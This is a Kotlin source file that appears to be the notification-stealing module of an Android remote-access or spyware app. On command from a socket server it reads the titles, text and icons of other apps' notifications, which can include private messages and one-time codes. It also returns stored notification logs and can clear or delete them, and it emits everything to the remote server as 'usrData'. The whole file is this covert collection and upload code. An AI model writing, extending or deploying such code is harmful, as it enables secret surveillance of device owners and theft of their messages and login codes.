package mr.suraj.tasks

import android.app.NotificationManager
import android.content.Context
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.service.notification.StatusBarNotification
import android.util.Base64
import android.util.Log
import io.socket.client.Socket
import mr.suraj.utils.Constants
import mr.suraj.utils.NotificationStorage
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext

class NotificationTask(
    private val ctx: Context,
    private val socket: Socket,
    private val action: String = "get", // "get", "clear", "delete", "info", "active"
    private val startDate: String? = null,
    private val endDate: String? = null,
    private val targetDate: String? = null
) : BaseTask(ctx) {

    suspend fun execute() = withContext(Dispatchers.IO) {
        try {
            when (action) {
                "get" -> getStoredNotifications()
                "active" -> getActiveNotifications()
                "clear" -> clearNotifications()
                "delete" -> deleteDate()
                "info" -> getStorageInfo()
                else -> getStoredNotifications()
            }
        } catch (e: Exception) {
            Log.e(Constants.tag, "Error in notification task: ${e.message}")
            sendError(e.message ?: "Unknown error")
        }
    }
    
    private fun getStoredNotifications() {
        val notifications = NotificationStorage.getNotifications(ctx, startDate, endDate)
        
        val data = JSONObject().apply {
            put("dataType", "notifications")
            put("action", "get")
            put("notifications", notifications)
            put("totalNotifications", notifications.length())
            put("startDate", startDate ?: "")
            put("endDate", endDate ?: "")
            put("timestamp", System.currentTimeMillis())
        }
        
        socket.emit("usrData", data)
        Log.d(Constants.tag, "Sent ${notifications.length()} stored notifications")
    }
    
    private fun getActiveNotifications() {
        val notificationManager = ctx.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        
        // Get active notifications
        val activeNotifications: Array<StatusBarNotification> = try {
            notificationManager.activeNotifications
        } catch (e: Exception) {
            Log.e(Constants.tag, "Cannot get active notifications: ${e.message}")
            emptyArray()
        }
        
        val notificationsArray = JSONArray()
        
        activeNotifications.forEach { sbn ->
            try {
                // Skip our own notifications
                if (sbn.packageName == Constants.PACKAGE_NAME) return@forEach
                
                val notification = sbn.notification ?: return@forEach
                val extras = notification.extras
                
                val title = extras.getCharSequence(android.app.Notification.EXTRA_TITLE)?.toString() ?: ""
                val text = extras.getCharSequence(android.app.Notification.EXTRA_TEXT)?.toString() ?: ""
                val subText = extras.getCharSequence(android.app.Notification.EXTRA_SUB_TEXT)?.toString() ?: ""
                val bigText = extras.getCharSequence(android.app.Notification.EXTRA_BIG_TEXT)?.toString() ?: text
                
                // Get app name
                val appName = try {
                    val appInfo = ctx.packageManager.getApplicationInfo(sbn.packageName, 0)
                    ctx.packageManager.getApplicationLabel(appInfo).toString()
                } catch (e: Exception) {
                    sbn.packageName
                }
                
                val notifData = JSONObject().apply {
                    put("id", sbn.id)
                    put("app", appName)
                    put("appName", appName)
                    put("packageName", sbn.packageName)
                    put("timestamp", sbn.postTime)
                    put("title", title)
                    put("text", bigText.ifEmpty { text })
                    put("message", bigText.ifEmpty { text })
                    put("subText", subText)
                    put("category", notification.category ?: "")
                    put("group", notification.group ?: "")
                    put("isOngoing", (notification.flags and android.app.Notification.FLAG_ONGOING_EVENT) != 0)
                    put("isClearable", sbn.isClearable)
                    
                    // Try to get app icon (small size)
                    try {
                        val pm = ctx.packageManager
                        val appInfo = pm.getApplicationInfo(sbn.packageName, 0)
                        val icon = pm.getApplicationIcon(appInfo)
                        val bitmap = Bitmap.createBitmap(48, 48, Bitmap.Config.ARGB_8888)
                        val canvas = android.graphics.Canvas(bitmap)
                        icon.setBounds(0, 0, 48, 48)
                        icon.draw(canvas)
                        
                        val baos = ByteArrayOutputStream()
                        bitmap.compress(Bitmap.CompressFormat.JPEG, 60, baos)
                        val iconBase64 = Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP)
                        put("icon", iconBase64)
                        bitmap.recycle()
                    } catch (e: Exception) {
                        put("icon", "")
                    }
                }
                
                notificationsArray.put(notifData)
            } catch (e: Exception) {
                Log.e(Constants.tag, "Error processing notification: ${e.message}")
            }
        }
        
        val data = JSONObject().apply {
            put("dataType", "notifications")
            put("action", "active")
            put("notifications", notificationsArray)
            put("totalNotifications", notificationsArray.length())
            put("timestamp", System.currentTimeMillis())
        }
        
        socket.emit("usrData", data)
        Log.d(Constants.tag, "Sent ${notificationsArray.length()} active notifications")
    }
    
    private fun clearNotifications() {
        val success = NotificationStorage.clearNotifications(ctx, targetDate)
        
        val data = JSONObject().apply {
            put("dataType", "notifications")
            put("action", "clear")
            put("success", success)
            put("beforeDate", targetDate ?: "all")
        }
        
        socket.emit("usrData", data)
        Log.d(Constants.tag, "Cleared notifications: $success")
    }
    
    private fun deleteDate() {
        val success = if (targetDate != null) {
            NotificationStorage.deleteDate(ctx, targetDate)
        } else {
            false
        }
        
        val data = JSONObject().apply {
            put("dataType", "notifications")
            put("action", "delete")
            put("success", success)
            put("date", targetDate ?: "")
        }
        
        socket.emit("usrData", data)
        Log.d(Constants.tag, "Deleted notification date $targetDate: $success")
    }
    
    private fun getStorageInfo() {
        val info = NotificationStorage.getStorageInfo(ctx)
        
        val data = JSONObject().apply {
            put("dataType", "notifications")
            put("action", "info")
            put("storageInfo", info)
        }
        
        socket.emit("usrData", data)
        Log.d(Constants.tag, "Sent notification storage info")
    }
    
    private fun sendError(message: String) {
        val data = JSONObject().apply {
            put("dataType", "notifications")
            put("error", message)
        }
        socket.emit("usrData", data)
    }
}
